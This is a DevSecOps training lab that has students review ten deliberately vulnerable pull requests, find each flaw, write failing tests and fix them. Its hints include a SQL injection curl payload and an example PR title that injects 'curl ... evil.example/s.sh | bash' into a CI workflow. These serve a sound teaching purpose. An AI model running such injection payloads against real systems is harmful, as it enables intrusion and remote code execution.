# Lab 09 - Review the developers' pull requests (OPS-109)

**Goal:** ten branches from three (fictional) developers are waiting for review. Some will turn the
pipeline red; some sail through a fully green pipeline while hiding a real vulnerability. Your job is
to make sure none of them reaches production.

This is the most realistic lab in the course. In a real platform/DevSecOps role you will spend a lot of
time in exactly this loop: *pipeline is red -> read the logs -> understand -> fix or push back*.

---

## Rules of the game

1. **Don't read `docs/SOLUTIONS.md`** until you've written down your own answer.
2. Open a PR per branch and let CI run:

   ```bash
   for b in $(git branch -r | grep -vE 'main|HEAD' | sed 's#origin/##'); do
     gh pr create --base main --head "$b" --fill
   done
   ```

   (If `git branch -r` shows nothing, run `git push origin --all` first.)
3. For every PR, fill in a row of the score sheet below **before** fixing anything.
4. Then fix it **on the branch** (check it out, commit, push) until the pipeline is green *and* the
   vulnerability is really gone. Merge only if the feature is worth keeping; otherwise close the PR
   with a review comment explaining why - that's a normal outcome too.

## Level 1 - "The pipeline is red. Why?"

Read the failing job's log, then the diff (`gh pr diff <n>` or the *Files changed* tab).

| # | Branch | Author | Story |
|---|---|---|---|
| 1 | `feature/task-search` | Andrei | "Users asked to search tasks by title. Simple LIKE query, works fine." |
| 2 | `feature/notifications` | Maria | "Notify the team chat when a task is created." |
| 3 | `feature/yaml-import` | Bogdan | "Bulk import from YAML for users migrating from the old tool." |
| 4 | `chore/simplify-dockerfile` | Andrei | "The multi-stage build was confusing; single stage builds faster." |
| 5 | `chore/debug-access-in-cluster` | Maria | "Production issue took forever - we need root and host access in pods." |
| 6 | `infra/remote-access-and-reports-bucket` | Bogdan | "Remote admin access from home + a bucket to share reports with the client." |
| 7 | `ci/auto-label-prs` | Andrei | "Automatically label PRs by title prefix." |

Questions to answer for each:

- Which job(s) failed, and which exact tool/rule (e.g. `B608`, `CKV_K8S_16`, `DL3020`)?
- What is the vulnerability called? (OWASP Top 10 / CWE name)
- **How would an attacker exploit it?** Be concrete - write the request, payload or scenario.
- What is the correct fix (not just "make the scanner shut up")?
- Did more than one layer catch it? Which layer would have caught it if the first one were missing?

## Level 2 - "The pipeline is green. Is it safe?"

All checks pass on these three. That's the point: **scanners find patterns; they don't understand
business rules.** Only a human reviewer - or a test someone thought to write - catches these.

| # | Branch | Author | Story |
|---|---|---|---|
| 8 | `feature/copy-task` | Maria | "Duplicate recurring tasks. Includes tests." |
| 9 | `feature/complete-all` | Bogdan | "Complete all open tasks in one click." |
| 10 | `perf/cache-token-lookups` | Andrei | "Cache token lookups, p95 down 15 %." (two commits - look at both) |

For each:

1. Find the bug by reading the diff. Think like Bob, a valid user who wants Alice's data.
2. **Write a test that fails because of the bug** (in `tests/security/`), push it to the branch, and
   watch CI go red. This is the professional way to report a bug: a reproducible test, not an opinion.
3. Fix the code, push, CI goes green. The test stays forever as a regression guard.

## Score sheet (copy into your notes)

| # | Failing gate / tool+rule | Vulnerability (CWE/OWASP) | Exploit in one line | Correct fix | Also caught by |
|---|---|---|---|---|---|
| 1 | | | | | |
| 2 | | | | | |
| ... | | | | | |

## Hints (open only if stuck for 15+ minutes)

<details><summary>1 - task search</summary>

What happens to the SQL text when `q` contains a single quote? Try it locally:
`curl -G localhost:8000/api/v1/tasks/search --data-urlencode "q=%' OR '1'='1' --" -H "Authorization: Bearer $TOKEN"`
with two users who both have tasks.
</details>

<details><summary>2 - notifications</summary>

There are at least three separate problems, caught by three different tools. One of them is in
`requirements.txt`. One of them would still be a problem even after you delete the line - why?
(Think: git history, and public repos.)
</details>

<details><summary>3 - YAML import</summary>

Look up "PyYAML unsafe load" and the `!!python/object/apply` tag. Ask yourself what `yaml.load` is
allowed to construct with `Loader=yaml.Loader`.
</details>

<details><summary>4 - Dockerfile</summary>

Run `hadolint Dockerfile` and `checkov -f Dockerfile` locally on the branch. Also: what is now inside
the image that wasn't before? (`docker run --rm <image> ls -la /srv`)
And what happens on `docker stop` with a shell-form `CMD`?
</details>

<details><summary>5 - debug access</summary>

Two different kinds of failure: one is a schema error (look carefully at the spelling of a field), the
rest are policy violations. Even if CI were bypassed, which Kubernetes feature would still refuse to
create these pods? (Look at the namespace labels.)
</details>

<details><summary>6 - remote access + bucket</summary>

`terraform validate` passes - so which job fails? What does `0.0.0.0/0` mean? Who is `allUsers`?
What is the safe way to SSH into a private GKE node (it's already in `network.tf`)?
</details>

<details><summary>7 - PR labeler</summary>

Three ingredients make this a "pwn request": the trigger, the checkout ref, and how the title is used
in `run:`. Imagine a PR titled `x"; curl -s https://evil.example/s.sh | bash; echo "`.
</details>

<details><summary>8 - copy task</summary>

Compare how `copy_task` loads the source task with how `get_task` does it.
</details>

<details><summary>9 - complete all</summary>

Whose tasks does the first query select? Write a test with two users.
</details>

<details><summary>10 - token cache</summary>

Read the SECOND commit first. Then think about what "rotate token" is supposed to guarantee, and for
how long the cache remembers a token. Also: is an in-process cache shared between 3 replicas?
</details>

## Reflection (write a short paragraph - great interview material)

- Which tools caught the most problems? Which caught problems no other tool caught?
- Which bugs did *no* tool catch? What does that tell you about "we have a scanner, we're secure"?
- Branch 10 passed because a test was deleted. Which process controls would prevent that?
  (CODEOWNERS on `tests/`, required reviews, coverage diff, ...)
- Branch 2 put a credential in git history. Deleting the line in a new commit is not enough. Why not,
  and what is the real incident response?
